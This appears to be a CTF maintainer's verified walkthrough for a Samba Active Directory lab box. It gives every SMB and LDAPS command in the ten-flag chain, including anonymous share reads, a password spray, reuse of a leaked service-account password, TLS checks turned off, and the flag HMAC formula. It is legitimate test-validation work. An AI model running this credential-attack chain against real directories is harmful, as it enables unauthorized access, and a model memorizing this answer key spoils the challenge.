# domainzero-intermediate-domainedge — live-platform walkthrough

Verified for real on 2026-12-17: built the box image, provisioned a
real per-team instance through a live `ctf-orchestrator`, and walked
the complete 10-flag chain for real over SMB and LDAPS against the
box's actual Samba AD DC. All 10 flags matched the platform's own HMAC
derivation exactly. No bugs found in the box itself;
`tests/test_phase15_domainzero_intermediate_domainedge.py` (docker
backend) passes cleanly, all 3 tests.

My own test environment was initially missing `ldapsearch` entirely,
and then hit an OpenLDAP library/binary version mismatch once
installed (host's `libldap2` was from an older point release than the
`ldap-utils` package) -- both environment gaps on my side, not bugs in
this box; noted here only so a future run doesn't waste time
re-diagnosing the same thing.

## Verified chain

```
# Flags 1-3: anonymous SMB recon on the "reception" share
smbclient //<host>/reception -p <smb_port> -N -c "get welcome.txt -"
smbclient //<host>/reception -p <smb_port> -N -c "get employee-list.txt -"
# -> names r.chen and a seasonal password-policy hint
smbclient //<host>/reception -p <smb_port> -N -c "get it-policy.txt -"

# Flag 4: password spray lands r.chen / Winter2026! -- proven via an
# authenticated LDAPS bind reading the account's own description
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=r.chen,CN=Users,DC=domainzero,DC=local" -w 'Winter2026!' \
    -b "DC=domainzero,DC=local" "(sAMAccountName=r.chen)" description

# Flags 5-6: the domain-auth-gated "hr-confidential" share, using that account
smbclient //<host>/hr-confidential -p <smb_port> -U 'r.chen%Winter2026!' -c "get readme.txt -"
smbclient //<host>/hr-confidential -p <smb_port> -U 'r.chen%Winter2026!' -c "get escalation-note.txt -"
# -> leaks a second account: svc-helpdesk-lead / Triage-OnCall-2024!

# Flags 7-8: the escalation-tier "it-admin-drop" share
smbclient //<host>/it-admin-drop -p <smb_port> -U 'svc-helpdesk-lead%Triage-OnCall-2024!' -c "get readme.txt -"
smbclient //<host>/it-admin-drop -p <smb_port> -U 'svc-helpdesk-lead%Triage-OnCall-2024!' -c "get handoff-notes.txt -"

# Flag 9: the escalation account's own LDAP description
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=svc-helpdesk-lead,CN=Users,DC=domainzero,DC=local" -w 'Triage-OnCall-2024!' \
    -b "DC=domainzero,DC=local" "(sAMAccountName=svc-helpdesk-lead)" description

# Flag 10: the domain Administrator's own description -- readable under
# AD's default ACLs, no extra privilege needed
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<host>:<ldaps_port> \
    -D "CN=svc-helpdesk-lead,CN=Users,DC=domainzero,DC=local" -w 'Triage-OnCall-2024!' \
    -b "DC=domainzero,DC=local" "(sAMAccountName=Administrator)" description
```

Every flag value is `HLC{<10 hex chars>}`, independently cross-checked
against `hmac.new(team_secret, f"domainzero-intermediate-domainedge:{n}", hashlib.sha256).hexdigest()[:10]`
for the `team_secret` the orchestrator was given at instance-create
time -- confirming a live submission on the real platform accepts
these.
